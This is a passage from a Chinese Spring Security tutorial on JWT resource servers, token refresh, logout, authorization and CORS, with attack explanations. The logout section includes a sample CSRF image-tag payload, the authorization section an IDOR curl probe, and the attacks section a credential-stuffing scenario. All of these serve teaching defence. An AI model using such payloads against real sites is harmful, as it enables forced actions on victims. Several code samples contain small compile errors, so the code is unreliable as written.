</dependency>
```

Boot 管理版本。底层 JWT 解码需要 JOSE 支持，Starter 会协调依赖。

实例：引入后与“手写 nimbus”的关系（依赖树视角）。

```bash
./mvnw dependency:tree -Dincludes=com.nimbusds
# spring-boot-starter-oauth2-resource-server
# └── spring-security-oauth2-resource-server
#     └── nimbus-jose-jwt          ← 55-57节的解析/验签引擎在这里
# 你自己 import com.nimbusds.* 的场景: 只剩"自定义签发"(98节)与特殊 validator —
# 验证主链路全由 Starter 的 NimbusJwtDecoder 封装(93节)
```

## 91. Issuer 配置

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: https://auth.example.com
          audiences: task-api
```

Resource Server 使用 metadata/JWK Set 验证签名，TTL 等待时间以配置为准；默认验证时间和 issuer；audience 应明确配置。

实例：issuer-uri 背后的三次自动请求（启动日志证据）。

```text
启动时(Boot 自动):
① GET https://auth.example.com/.well-known/oauth-authorization-server
   → metadata: {"issuer":"https://auth.example.com",
                "jwks_uri":"https://auth.example.com/oauth2/jwks", ...}
② GET {jwks_uri} → 公钥集(97节缓存)
③ 据此构建 NimbusJwtDecoder: 验签(RS256白名单)+时间+iss 校验器

DEBUG 日志对号(logging.level.org.springframework.security.oauth2=DEBUG):
"Performing OAuth2 Authorization Metadata Request"   ← ①
"Fetching JWK Set" / "Retained JWK(s)"               ← ②
// 排障钩子: 启动失败 "Couldn't retrieve remote JWKSet" → 
//   auth 服务不可达/证书问题 — 145节"某服务无效"的起点
```

## 92. SecurityFilterChain

```java
@Bean
SecurityFilterChain jwtSecurity(HttpSecurity http) throws Exception {
    return http
        .sessionManagement(session -> session
            .sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/public/**").permitAll()
            .requestMatchers(HttpMethod.DELETE, "/api/tasks/**")
                .hasAuthority("SCOPE_task.delete")
            .anyRequest().authenticated())
        .oauth2ResourceServer(oauth2 -> oauth2
            .jwt(Customizer.withDefaults()))
        .build();
}
```

CSRF 是否关闭要看凭据传输方式。如果只接受 Authorization Header，可按威胁模型关闭；若同时接受 Cookie，则不能照搬。

实例：这套链的验收矩阵（scope 授权的 curl 版）。

```bash
# 无 Token:
curl -i localhost:8080/api/tasks
# 401 WWW-Authenticate: Bearer

# 有 task.read scope:
curl -i -H 'Authorization: Bearer <scope="task.read task.write">' localhost:8080/api/tasks
# 200

# 删除需要 task.delete scope:
curl -i -X DELETE -H 'Authorization: Bearer <同上>' localhost:8080/api/tasks/7
# 403 — scope 里没有 task.delete(InsufficientScope)

# 带 task.delete:
curl -i -X DELETE -H 'Authorization: Bearer <scope含task.delete>' localhost:8080/api/tasks/7
# 204
# STATELESS 验证(39节): 全程 redis keys 'spring:session:*' 数量不变 — 会话零创建
```

## 93. 验证流程

```text
Authorization: Bearer token
→ BearerTokenAuthenticationFilter
→ JwtAuthenticationProvider
→ JwtDecoder 验签和验证 claims
→ JwtAuthenticationConverter 映射权限
→ SecurityContext
→ Controller/Service
```

实例：流程各环节的异常→响应对照（每个 401 都有名字）。

```text
异常(在链路哪层抛)                       客户端看到的
BadJwtException(签名不匹配, 53节)        401 + error="invalid_token"
JwtValidationException(exp 过期, 62节)    401 + "Jwt expired at ..."
iss 不匹配(60节)                          401 + "The iss claim is not valid"
aud 不匹配(61节)                          401 + "The aud claim is not valid"
权限不足(Converter 映射后, 92节)           403(身份有效但 scope 不够)

排障技巧: 响应体/WWW-Authenticate 头的 description 就是链路定位符 —
  401+签名错 → 55-57节方向(密钥/算法)
  401+claims 错 → 58-66节方向(验证器配置)
  403 → 94-95节方向(权限映射)
```

## 94. 权限映射

Spring 默认常将 scope 映射为 `SCOPE_xxx`。自定义 claim 角色需显式 Converter，并对允许值做约束：

```java
JwtGrantedAuthoritiesConverter scopes =
    new JwtGrantedAuthoritiesConverter();
scopes.setAuthoritiesClaimName("scope");
scopes.setAuthorityPrefix("SCOPE_");
```

实例：默认映射 + 自定义 roles claim 的双轨 Converter。

```java
@Bean
JwtAuthenticationConverter jwtAuthenticationConverter() {
    var scopes = new JwtGrantedAuthoritiesConverter();
    scopes.setAuthoritiesClaimName("scope");       // scope: "task.read task.write"

    var roles = new JwtGrantedAuthoritiesConverter();
    roles.setAuthoritiesClaimName("roles");          // roles: ["ADMIN"] (自定义数组 claim)
    roles.setAuthorityPrefix("ROLE_");
    roles.setAuthoritiesClaimDelimiter(",");          // 数组 claim 无需分隔符(数组逐项)

    var both = new JwtAuthenticationConverter();
    both.setJwtGrantedAuthoritiesConverter(jwt -> {
        var merged = new ArrayList<GrantedAuthority>();
        merged.addAll(scopes.convert(jwt));
        merged.addAll(roles.convert(jwt));
        return merged;                                // [SCOPE_task.read, ROLE_ADMIN]
    });
    return both;
}
// "对允许值做约束"(正文): roles 来自外部 claim — 映射层校验
//   roles 允许集 = {USER, ADMIN}; 传入 "SUPERROOT" → 映射为空并告警(而不是透传)
//   防止上游 claim 污染本地权限语义(65节陈旧问题之外的"脏数据"问题)
```

## 95. 自定义验证器

除 issuer/timestamp，还应验证 audience、token type、租户等。组合 `OAuth2TokenValidator<Jwt>`，不要在 Controller 中零散校验。

实例：三合一验证器（aud + typ + 租户）的正式装配。

```java
@Bean
OAuth2TokenValidator<Jwt> tokenValidators() {
    return new DelegatingOAuth2TokenValidator<>(
            // ① audience(61节的配置等价物, 显式版):
            new JwtClaimValidator<List<String>>("aud",
                    aud -> aud != null && aud.contains("task-api")),
            // ② token 类型(66节隔离):
            new JwtClaimValidator<String>("typ", "at+jwt"::equals),
            // ③ 租户(多租户 SaaS):
            new JwtClaimValidator<String>("tenant",
                    t -> t != null && tenants.known(t)),
            // ④ denylist 在线检查(76节):
            jwt -> denylist.isRevoked(jwt)
                    ? OAuth2TokenValidatorResult.failure(new OAuth2Error("revoked"))
                    : OAuth2TokenValidatorResult.success());
    // 全部进验证链 → 任何一个失败 = 401 with 对应描述
    // 反面(正文): Controller 里 if(jwt.getClaim("tenant")==null) return 403 —
    //   零散校验的三个问题: 遗漏新接口/绕过(直调 Service)/无法测试(136节)
}
```

## 96. Clock Skew

只允许小范围时钟偏差，并保证服务器 NTP。把 skew 设置数十分钟会实质延长 Token 有效期。

实例：skew 的参数化实验（三个值的三种行为）。

```java
NimbusJwtDecoder decoder = ...;
OAuth2TokenValidator<Jwt> withClockSkew = new JwtTimestampValidator(
        Duration.ofSeconds(60));                        // ← skew 配置点
decoder.setJwtValidator(withClockSkew);
```

```text
exp=10:00:00 的 Token, 在 10:00:xx 到达:
skew=0      → 10:00:01 即拒绝(严格, 但跨服务器时钟漂移 1s 就误杀)
skew=60s    → 10:01:00 前都通过(推荐: 容忍 NTP 正常漂移)
skew=30min  → 10:30 前都通过 — exp=5min 的 Token 实际能用 35min(62节算术)!
→ 纪律: skew 与 exp 的比例应 ≤ 1:5; "数十分钟"=把短期 Token 偷偷变长期
   且 skew 不是时钟漂移的解药 — NTP 同步才是(基础设施项)
```

## 97. JWK 缓存与轮换

资源服务器缓存公钥并按 kid 选择。认证服务器轮换时应先发布新公钥，再签发新 key Token；最后等待旧 Token 过期后移除旧公钥。

实例：缓存行为与“先发公钥后签发”的次序实验。

```text
观察缓存(RemoteJWKSet 默认):
① 首次请求 → DEBUG: "Retrieved JWK set(s)" → 本地缓存(默认可配置)
② 后续请求 → 直接用缓存(无网络)
③ 新 kid 的 Token 到来 → 缓存未命中 → 重新拉 JWKS → 找到 → 验证过

次序错误的现场(反面: 先签发后发公钥):
T0 签发端切到 key-2026-04(但 JWKS 还没有它)
T1 用户带新 kid 的 Token 到资源服务器 → 缓存/JWKS 都查无此 kid → 401 "unknown kid"
   → 缓存还要等过期才重拉 → 故障窗口 = 缓存 TTL 内的部分用户 401
次序正确(78节日程 D-1 先发公钥): 缓存重拉时新旧并存 → 零故障切换
// 排障: "unknown kid" 激增 = 轮换次序错或缓存 TTL 太长(139节监控项)
```

## 98. 自定义 JWT 签发

单体练习可用 `JwtEncoder` 签发，但生产身份系统应优先成熟 Authorization Server/IdP。自建需要承担密码、MFA、客户端注册、同意、密钥轮换、刷新、撤销和审计全套安全职责。

实例：教学用 JwtEncoder 签发端点（第 14 章 101 节的后端实现）。

```java
@RestController
@RequestMapping("/api/auth")
public class TokenController {
    private final JwtEncoder encoder;      // spring-security-oauth2-jose

    @PostMapping("/login")
    public ResponseEntity<TokenResponse> login(@RequestBody LoginReq req) {
        Authentication auth = authenticationManager.authenticate(
                new UsernamePasswordAuthenticationToken(req.username(), req.password()));

        Instant now = Instant.now();
        JwtClaimsSet claims = JwtClaimsSet.builder()
                .issuer("https://auth.example.com")
                .subject(auth.getName())
                .audience(List.of("task-api"))
                .issuedAt(now)
                .expiresAt(now.plus(5, ChronoUnit.MINUTES))       // 67节短AT
                .jwtID(UUID.randomUUID().toString())               // 64节
                .claim("scope", "task.read task.write")
                .build();

        Jwt jwt = encoder.encode(JwtEncoderParameters.from(
                JwsHeader.with(MacAlgorithm.HS256).build(), claims));
        // 教学单体: HS256(54节单信任边界); 多服务换 RS256+JWKS(55节)
        return ResponseEntity.ok(new TokenResponse(jwt.getTokenValue(), "Bearer", 300));
    }
}
// 正文红线的分量: 这 ~25 行能跑, 但它只是"发 Token" — 
// 一个 IdP 的完整职责清单(密码/MFA/注册/同意/轮换/撤销/审计)每项都是一章;
// 生产用 Keycloak/Auth0/Spring Authorization Server — 本节代码用于理解 91节对端
```

---

# 十四、JSON 登录 API 设计

## 99. 登录请求

```http
POST /api/auth/login
Content-Type: application/json

{"username":"alice","password":"..."}
```

响应不要返回密码哈希、内部账户状态或详细失败原因。

实例：一次登录的“信息最小化”响应审查（正面/反面逐字段）。

```json
// ✗ 反面响应(每个字段都是泄露/承诺问题):
{
  "user": {"id": 42, "username": "alice",
           "passwordHash": "{bcrypt}$2a$10$...",     ← 哈希外泄(可离线爆破)
           "status": "PROBATION",                     ← 内部状态(社工素材)
           "lastLoginIp": "1.2.3.4"},
  "error": "密码错误(第2次, 还有3次锁定)",             ← 详细原因(枚举+锁定倒计时情报)
  "sessionId": "7fA3x9..."                            ← 与 Cookie 重复暴露
}

// ✓ 正面: 失败只给一句(11节), 成功干脆 204(100节)
{"message": "用户名或密码错误"}      // 失败
(204 + Set-Cookie)                  // 成功 — 详细资料走 /api/me(103节)
```

## 100. Session 响应

```http
HTTP/1.1 204 No Content
Set-Cookie: __Host-SESSION=...; Path=/; Secure; HttpOnly; SameSite=Lax
```

用户信息通过 `/api/me` 单独查询，简化登录响应。

实例：Session 模式的完整 curl 会话（登录→查询→注销三连）。

```bash
# ① 登录(成功就是 204, 什么正文都没有 — "最小响应"):
curl -i -c jar.txt -X POST localhost:8080/api/auth/login \
     -H 'Content-Type: application/json' \
     -H 'X-XSRF-TOKEN: 4a8c...' \
     -d '{"username":"alice","password":"..."}'
# HTTP/1.1 204
# Set-Cookie: __Host-SESSION=7fA3x9...; Path=/; Secure; HttpOnly; SameSite=Lax

# ② 需要用户信息时单独查(103节):
curl -b jar.txt localhost:8080/api/me
# {"id":42,"username":"alice","roles":["USER"]}    ← 此刻才返回资料

# ③ 注销(104节):
curl -i -b jar.txt -X POST localhost:8080/api/auth/logout -H 'X-XSRF-TOKEN: 4a8c...'
# HTTP/1.1 204  +  Set-Cookie: __Host-SESSION=; Max-Age=0 ...
# 设计收益: 登录响应永远简单稳定 — 用户资料结构变化不影响登录契约
```

## 101. JWT 响应

非浏览器客户端可返回：

```json
{
  "access_token": "...",
  "token_type": "Bearer",
  "expires_in": 300
}
```

浏览器 Refresh Token 优先放 HttpOnly Cookie，不返回给 JavaScript。

实例：浏览器场景的“分体式”响应（AT 在体，RT 在 Cookie）。

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: __Secure-REFRESH=v1x9kQ...; Path=/api/auth/refresh; Secure; HttpOnly; SameSite=Lax

{
  "access_token": "eyJhbGciOi...",       ← 给 JS 放内存(72节"仅内存"方案)
  "token_type": "Bearer",
  "expires_in": 300
}
```

```text
分体的安全账:
AT 在响应体: JS 可读 — 但它只活 5min 且页面刷新即丢(72节场景三)
RT 在 HttpOnly Cookie: JS 读不到(15节) → 22节"整仓搬家"只搬走 5 分钟的 AT
RT 的 Path 限定 /api/auth/refresh(19节): 业务请求根本不带它
// 反面: 响应体里同时给 refresh_token(JSON) → SPA 常存 localStorage → 双双裸奔
```

## 102. 刷新接口

```http
POST /api/auth/refresh
Cookie: __Host-REFRESH=...
X-CSRF-TOKEN: ...
```

验证 Refresh、状态、family、到期和重用，轮换并设置新 Cookie。

实例：刷新端点的完整实现（70 节时序的代码化，含重用检测）。

```java
@RestController
public class RefreshController {

    @PostMapping("/api/auth/refresh")
    public ResponseEntity<TokenResponse> refresh(
            @CookieValue("__Secure-REFRESH") String presented,
            HttpServletRequest request) {

        String presentedHash = sha256(presented);              // 库里只存哈希(152节)
        RefreshSession session = sessions.findActive(presentedHash)
                .orElseThrow(() -> new InvalidRefreshException());  // ① 未知/撤销/过期

        // ② 重用检测(70节T4-T6): 已用过的 token 再次出现 = 家族被偷
        if (session.usedAt() != null) {
            sessions.revokeFamily(session.familyId());         // 连坐整条链
            securityEvent.record("refresh-reuse", session.userId());
            throw new RefreshReuseDetectedException();         // → 强制重新登录
        }

        // ③ 状态检查: 用户封禁? 版本是否推进(80节)?
        User user = users.find(session.userId());
        if (user.banned() || session.iatBefore(user.logoutAllBefore()))
            throw new InvalidRefreshException();

        // ④ 轮换: 旧的标记已用, 签发新的对
        sessions.markUsed(session.id());
        String newRefresh = generateOpaque();                  // 高熵随机(69节)
        sessions.insert(new RefreshSession(session.familyId(), // 同家族延续(79节)
                session.userId(), sha256(newRefresh), expiry(30, DAYS)));
        String newAccess = tokenService.issue(user);           // 98节签发(带新权限!)

        ResponseCookie cookie = ResponseCookie.from("__Secure-REFRESH", newRefresh)
                .path("/api/auth/refresh").secure(true).httpOnly(true)
                .sameSite("Lax").maxAge(Duration.ofDays(30)).build();
        return ResponseEntity.ok()
                .header(HttpHeaders.SET_COOKIE, cookie.toString())
                .body(new TokenResponse(newAccess, "Bearer", 300));
        // 注意: 每次刷新重发 AT = 权限刷新点(65节陈旧的天然缓解)
    }
}
```

## 103. 当前用户

```http
GET /api/me
```

返回最少用户资料和前端所需权限提示。真正授权仍由后端执行。

实例：/api/me 的响应设计与“权限提示≠授权”的边界。

```java
@GetMapping("/api/me")
public Map<String, Object> me(@AuthenticationPrincipal Jwt jwt) {
    return Map.of(
            "id", jwt.getSubject(),
            "username", users.findUsername(jwt.getSubject()),
            // "权限提示": 前端用来画菜单/按钮(仅 UI!):
            "permissions", List.of("task.read", "task.write"));
    // 刻意不返回: 密码字段(99节)/内部状态/邮箱(需要时单独接口+用途)
}
```

```text
"前端隐藏按钮不是授权"(109节)的此节版本:
/api/me 告诉前端"你有 task.write" → 前端隐藏"删除"按钮
→ 攻击者无视 UI, 直接 curl DELETE /api/tasks/9
→ 后端的 hasAuthority("SCOPE_task.delete") 才是闸门(92节矩阵已验)
→ /api/me 的权限字段 = 显示优化; 后端授权 = 安全边界 — 两者永不可混同
```

## 104. 注销接口

Session：删除服务端会话。JWT：撤销 Refresh Family，清 Cookie；按策略 denylist 当前 Access 或等待短期过期。

注销使用 POST/DELETE 并防 CSRF，不使用 GET 改变状态。

实例：双模式的注销实现对照 + GET 注销的反面剧本。

```java
// Session 模式:
@PostMapping("/api/auth/logout")
public ResponseEntity<Void> logout(HttpServletRequest req) {
    request.getSession().invalidate();      // 31节动作B(主杀) — Spring 会同时发新Set-Cookie? 
    // 保险起见显式清 Cookie(31节动作A, Domain/Path 匹配!):
    ResponseCookie clear = ResponseCookie.from("__Host-SESSION", "")
            .path("/").secure(true).httpOnly(true).maxAge(0).build();
    return ResponseEntity.noContent()
            .header(HttpHeaders.SET_COOKIE, clear.toString()).build();
}

// JWT 模式:
@PostMapping("/api/auth/logout")
public ResponseEntity<Void> logout(@CookieValue("__Secure-REFRESH") String rt,
                                   @AuthenticationPrincipal Jwt access) {
    sessions.revokeFamilyOf(sha256(rt));    // 79节: 断该设备刷新链
    denylist.revoke(access);                // 76节(可选): 立即废当前 AT — 
                                            //   或省略此行走 75节"等5分钟"
    return noContentWithClearedRefreshCookie();
}
```

```text
GET 注销的反面剧本(为什么"不使用 GET"):
<img src="https://app.example.com/logout">   ← 恶意邮件里的图片
受害者加载 → GET /logout → 会话被杀(强制下线骚扰)
甚至: <img src="/transfer?..."> — 若转账也 GET(46节缝隙③) → 资损
→ 状态变更 = POST/DELETE + CSRF Token — 两个纪律互相成全
```

---

# 十五、授权

## 105. RBAC

基于角色：USER、ADMIN。角色是权限集合，不应让业务代码散落大量字符串判断。

实例：从“字符串满天飞”到“角色表”的重构对照。

```java
// ✗ 反面(散落判断, 三个月后的样子):
if ("ADMIN".equals(user.getRole())) { ... }
if (user.getRole().equals("MANAGER") || user.getRole().equals("ADMIN")) { ... }
if (List.of("ADMIN","SUPER","OPS").contains(user.getRole())) { ... }   // 三处三样

// ✓ 角色=权限集合(数据驱动):
// roles: ADMIN → [task.delete, user.manage, report.read]
//        USER  → [task.read, task.write]
@PreAuthorize("hasAuthority('task.delete')")
public void delete(long id) { ... }        // 判断的是"能力"不是"头衔"
// 新增 OPS 角色拥有 task.delete? 改数据(角色-权限表), 代码零改动
// 审计: 一次"谁能删任务"的盘点 = 一条 SQL(而非 grep 全代码库)
```

## 106. Scope

OAuth Token 常使用 `task.read`、`task.write` 等 scope，表示 Client 获得的授权范围。Scope 不一定等于组织角色。

实例：role 与 scope 的“坐标系差异”（一次越权误配的现场）。

```text
同一枚 Token 里两套体系并存(94节双轨):
  roles: ["ADMIN"]                    ← 组织维度: alice 是管理员(人的属性)
  scope: "task.read task.write"       ← 委托维度: 本次授权 client 只拿到读写(无 delete)

事故现场(把两个坐标系混用):
接口 A: hasRole('ADMIN') → alice 通过
接口 B: hasAuthority('SCOPE_task.delete') → alice 的 client 没申请此 scope → 403
开发者困惑: "她是 ADMIN 为什么 403?"
→ 因为 B 判断的是"客户端被授权做什么"(88节用户授权页勾选的结果),
   不是"用户是谁" — admin 的身份 ≠ 该 App 拿到了全部权限
// 权限优先级: 接口敏感度高 → scope(最小委托); 组织管理 → role
```

## 107. URL 授权

```java
.requestMatchers("/admin/**").hasRole("ADMIN")
```

入口层保护，但不能完成对象所有权判断。

实例：URL 层“放行了一个本来不该的人”的穿透实验。

```java
.requestMatchers("/api/tasks/**").hasRole("USER")   // 看似安全
```

```bash
# alice(USER) 访问 bob 的任务 — URL 层全绿:
curl -i -H "Authorization: Bearer <alice>" localhost:8080/api/tasks/7
# 200 ✗✗ — URL 只判断了"你是 USER"(角色), 
#         "任务7是不是你的"它根本不知道(路径里没有这个信息)
# → URL 授权是"大门卫"(挡外人), 对象授权是"房门锁"(109节) — 两道门都要有
```

## 108. 方法授权

```java
@EnableMethodSecurity

@PreAuthorize("hasRole('ADMIN') or #ownerId == authentication.name")
public List<Task> findForOwner(String ownerId) { ... }
```

表达式不要过度复杂，复杂规则放专用 AuthorizationService。

实例：表达式从“一行”长成“该搬家”的三步演化。

```java
// v1 合理起步:
@PreAuthorize("#ownerId == authentication.name")
public List<Task> findForOwner(String ownerId);

// v2 加了管理员例外(还行):
@PreAuthorize("hasRole('ADMIN') or #ownerId == authentication.name")

// v3 再加部门共享+审计豁免(警报!):
@PreAuthorize("(hasRole('ADMIN') and #ownerId != 'system') or "
    + "(#ownerId == authentication.name) or "
    + "@deptService.shares(authentication.name, #ownerId) ...")
// ✗ 表达式没人看得懂; 单测只能整方法跑; 规则复用靠复制

// v4 重构(正文"专用服务"):
@PreAuthorize("@taskAuth.canRead(#ownerId, authentication)")   // 一行门面
public List<Task> findForOwner(String ownerId);

@Component("taskAuth")
class TaskAuthorizationService {
    public boolean canRead(String ownerId, Authentication auth) {
        if (ownerId.equals(auth.getName())) return true;
        if (auth.getAuthorities().contains(SimpleGrantedAuthority("ROLE_ADMIN"))
                && !"system".equals(ownerId)) return true;
        return deptService.shares(auth.getName(), ownerId);    // 复杂规则有名字/可单测
    }
}
```

## 109. 对象级授权

已登录用户不能修改他人的 `taskId`：

```sql
UPDATE tasks SET ...
WHERE id = ? AND owner_id = ?
```

或 Service 查询归属并授权。前端隐藏按钮不是授权。

实例：两种实现姿势 + 竞态上的差异（IDOR 的最后防线）。

```java
// 姿势① 条件更新(一条 SQL, 天然原子 — 竞态安全):
int rows = jdbc.update("""
    UPDATE tasks SET title = ? WHERE id = ? AND owner_id = ?""",
    newTitle, taskId, currentUserId);
if (rows == 0) throw new ForbiddenException();      // 不存在或不属于你 — 同样403(不泄露哪个)

// 姿势② 先查后改(可给出具体错误, 但要同事务):
@Transactional
public void rename(long taskId, String title, String userId) {
    Task t = repository.findById(taskId)
            .orElseThrow(TaskNotFoundException::new);
    if (!t.ownerId().equals(userId))
        throw new ForbiddenException();
    t.rename(title);      // 事务内持有行 → ①②效果等价(锁保护窗口)
}
// ①适合"纯改"; ②适合"改前要看业务状态"(已关闭的任务不可改名之类)
// 验收(113节同款): bob 改 alice 的任务 → 403; alice 改自己的 → 200
```

## 110. Token 权限陈旧

JWT 角色在过期前不会自动变化。管理员撤权立即生效需求，可缩短 Token、在线检查版本或使用 opaque token。

实例：三级“撤权时效”套餐的选型表（65 节实验的工程化）。

```text
需求分级            方案                          撤权延迟     每请求成本
普通权限(读/评论)   AT 15min(75节)                ≤15min      0(离线)
敏感权限(改价/审批) AT 5min + 刷新时重算 scope      ≤5min       0
高危权限(admin类)   ①敏感接口查 token_version(77节) ≈缓存30s     1次查询(可缓存)
                  ②或 opaque introspection(81节)   即时         1次查询
                  ③或高危操作二次认证(27节)          操作时       —

一套组合拳的落地示例:
普通接口: hasAuthority + 纯 JWT(92节)
/admin/**: @PreAuthorize + token_version 检查(一个 Filter 搞定)
/transfer: 上述 + 近期认证检查(authTime < 30min 否则重输密码)
→ 分层付费: 95% 流量零成本, 5% 敏感操作付查询成本 — 而不是全站背查询
```

---

# 十六、CORS 与认证

## 111. CORS 不是认证

CORS 只限制浏览器脚本读取跨源响应，curl/恶意服务器不受影响。后端必须验证凭据和权限。

实例：一个“CORS 全开但数据安全”的对照实验。

```bash
# 假设以为"配好 CORS=安全", 再看非浏览器:
curl -i https://api.example.com/api/tasks
# 401 ← CORS 呢? 根本不适用!
```

```text
CORS 的真实管辖范围(一张定位图):
  浏览器里的 JS 发起跨源 fetch ──→ 这是 CORS 唯一的舞台
    ├─ 服务器允许 → 浏览器把响应交给 JS 读取
    └─ 服务器拒绝 → 浏览器拦截(JS 拿不到响应体)
  curl/Postman/服务端调用 ──→ CORS 不存在(它只是响应头, 非浏览器不解析)
  恶意服务器直接打你的 API ──→ 同上, 无 CORS — 但它也没有凭据!
→ 组成防御的是"凭据验证"(本教程全部章节), CORS 只是"浏览器前端体验"的配置
→ 把 CORS 当安全措施 = 把小区门禁摄像头当防盗门
```

## 112. Cookie 跨源

前端请求需 `credentials: include`，服务端明确允许 Origin 并 `allowCredentials(true)`。允许凭据时不能使用 `*` Origin。

实例：前后端分离（跨源）Session 方案的完整配置三件套。

```javascript
// 前端(每个请求):
fetch('https://api.example.com/api/tasks', {
  credentials: 'include'        // ① 缺了它浏览器根本不带 Cookie!
});
```

```java
// 后端:
@Bean
CorsConfigurationSource cors() {
    CorsConfiguration c = new CorsConfiguration();
    c.setAllowedOrigins(List.of("https://app.example.com"));  // ② 精确白名单
    c.setAllowCredentials(true);
    c.setAllowedMethods(List.of("GET", "POST", "DELETE"));
    c.setAllowedHeaders(List.of("Content-Type", "X-XSRF-TOKEN"));
    // ✗ setAllowedOrigins(List.of("*")) + allowCredentials(true)
    //   → Spring 启动直接拒绝(规范禁止) — 因为等于"任何站都能带 Cookie 请求"
    return source;
}
```

```bash
# 预检验证:
curl -i -X OPTIONS https://api.example.com/api/tasks \
     -H 'Origin: https://app.example.com' \
     -H 'Access-Control-Request-Method: DELETE'
# Access-Control-Allow-Origin: https://app.example.com
# Access-Control-Allow-Credentials: true        ← ②' 双向确认
```

## 113. Authorization Header

Bearer Header 会触发预检。CORS 要允许 `Authorization`，但这不影响服务器端 Token 验证。

实例：预检电文与“两套规则互不干扰”的说明。

```text
预检触发原因: Authorization 是非简单头 → 浏览器先发 OPTIONS:

OPTIONS /api/tasks
Access-Control-Request-Headers: authorization     ← 浏览器: 我想带这个头
(服务端须回:)
Access-Control-Allow-Headers: authorization        ← 允许之后才发真请求

"不影响服务端验证"(正文)的分层解释:
  CORS 处理的是"浏览器让不让 JS 发这个请求/读响应"
  Token 验证(92节链路)处理的是"发来的 Token 是否有效"
  → 攻击者的"浏览器"拦截不了; 服务器的验证也从不参考 CORS 头做安全决策
  → 常见误解"关掉 CORS 配置 Token 就失效了" — 两层完全正交
```

## 114. SameSite 与跨站

真正跨站前后端需要 `SameSite=None; Secure`，会扩大 CSRF 面，必须使用 Token 防护和精确 Origin 白名单。优先部署同站 BFF 可简化安全模型。

实例：跨站 Cookie 认证的“代价清单”（17 节 None 档 + 45 节 Token 的合账）。

```text
拓扑: app.example.com(前端) ↔ api.other-domain.com(API)  ← 真跨站
必须: Cookie SameSite=None; Secure(否则跨站请求不带 Cookie)
打开的口子与对价:
  ① None = 跨站全放行(17节矩阵) → CSRF Token 从"建议"变"必须"(45节全套)
  ② 白名单必须精确到 Origin(112节) — 通配=灾难
  ③ 第三方 Cookie 限制(浏览器策略收紧) → 跨站 Cookie 本身在退化 — 
     Safari/新版 Chrome 可能根本不发 → 功能性风险!

对照: 同站部署(app.api.example.com 同站)或 BFF(89节):
  SameSite=Lax 即可 → CSRF 面缩小; 无第三方 Cookie 焦虑
→ 正文"优先同站/BFF"不是审美, 是把三份成本清单换掉两份
```

---

# 十七、常见攻击与防护

## 115. Credential Stuffing

攻击者使用泄露密码批量登录。防护限流、MFA、泄露密码检查、异常登录检测。

实例：一次撞库的日志视角与四层拦截数据（示意）。

```text
攻击输入: 某论坛泄露的 1000 万 "邮箱:密码" 对
T0  攻击者对 task-api 的 /login 批量投放
逐层拦截(每层漏下来的进入下一层):
  L1 IP 限流(12节 byIp 桶)         → 拦下 70%(单 IP 高频)
  L2 账号限流(12节 byUser)          → 拦下 15%(分布式但集中轰几个号)
  L3 泄露密码库比对(注册/改密时已挡)  → 命中的密码根本进不了库
  L4 MFA                            → 密码撞对的 0.5% 被第二因子挡住
  最终成功 ≈ 0.01% — 且全部产生告警(140节)供人工封禁
监控特征(139节): 登录失败率/用户不存在占比激增; 失败原因分布突变
```

## 116. Session Fixation

登录后轮换 Session ID，拒绝 URL 携带 Session ID，使用框架默认保护。

实例：URL 传 Session ID 的旧形态与关闭它的理由。

```text
URL 会话形态: http://bank.example/transfer;jsessionid=xyz123
问题链:
① 链接里的 ID 会被: 复制给同事/存进书签/被 Referer 头带到外站 ✗✗✗
② 攻击者把带自己 ID 的链接发给受害者 — 28节剧本的最顺手的入口
③ 服务器日志/代理日志全在记 URL — 会话 ID 大面积留痕
防护(三层):
  Spring 默认不写 URL(仅 Cookie) — 保持;
  sessionFixation().changeSessionId()(40节) — 保持;
  若历史系统还在 URL 传 → 迁移到 Cookie + 立刻全量失效 URL 形态
```

## 117. Token Theft

防 XSS、HTTPS、短 Access、有界 Refresh、设备管理和异常使用检测。

实例：盗取后的“止损链条”（每环缩短什么）。

```text
假设: 攻击者已经拿到 AT+RT(最坏起点), 用户无感知:
T0    AT 有效期 5min → 裸奔上限 5 分钟(67节)
T+5   攻击者用 RT 刷新 → 轮换成功, 拿到新对(70节)… 
T+x   正版用户也刷新 → 重用检测触发(旧 RT 第二次出现) 
      → family 连坐撤销 → 攻击者的链断 + 用户被强制重登(安全事件通知) ✓
若无轮换/检测: RT 30 天有效 → 一个月静默冒充 ✗
纵深: 短AT(限AT暴露价值) + 轮换(给RT设"单代寿命") + 设备列表(用户看到陌生设备) 
     + 异地/异设备告警(140节) → 盗取从"失窃"变"事件响应"
```

## 118. Replay

Bearer Token 被复制即可重放。短期、jti、nonce（特定协议）、sender-constrained token、DPoP/mTLS 等可缓解，复杂度依场景。

实例：重放的“天然性”与两档缓解（成本对照）。

```text
为什么 Bearer 天然可重放:
验证方只看"Token 是否有效", 不看"谁带来的" — 复制品=原件(64节实验的10次200)

缓解档位(按成本):
L0 短期: AT 5min → 重放窗口天然有界(大多数场景的答案)
L1 jti+记录: 每请求查"已用 jti"(64节) → 第二次拒 — 状态成本/缓存(同83节)
L2 sender-constrained:
   DPoP: 客户端每请求附"用自己私钥签的证明" → 复制 Token 的贼没有私钥
   mTLS: 客户端证书绑定 → 只有持证书的通道可用
   适用: 支付级 API — 复杂度显著(密钥管理/库支持), 按威胁模型决定
```

## 119. JWT 算法攻击

固定算法白名单、使用成熟 JOSE 库、验证所有 claims、不接受 none、不信任 kid 路径。

实例：把 56/57 节合成一张“验证配置自检单”。

```text
□ 解码器构造时显式指定算法(RS256), 而非读 header 动态选(56节①)
□ none/不在白名单 → 天然 401(56节②)
□ kid 只做 JWKS 字典键, 无路径/SQL 拼接(57节)
□ 使用 Nimbus/Spring 封装, 不手写字节级 JOSE(库处理 padding/编码边角)
□ 全 claims 验证器在线(95节): iss/aud/exp/typ — "存在≠验证"(58节)
□ unknown-kid 激增有告警(轮换次序错 or 探测, 97节)
→ 每条对应的攻击剧本都在 56/57 节 — 自检单 = 知道为什么才勾选
```

## 120. Key 泄露

私钥/HMAC Secret 存秘密管理/HSM/KMS，最小权限、轮换和审计。泄露时立刻切换 key 并撤销旧 key。

实例：密钥的“存放矩阵”与一次泄露演练脚本。

```text
存放位置矩阵(按敏感度):
HS256 secret   → KMS/环境秘密管理(不进 Git! 不进 application.yml 明文!)
RS256 私钥     → KMS/HSM(签发服务运行时取用); 绝不打包进镜像
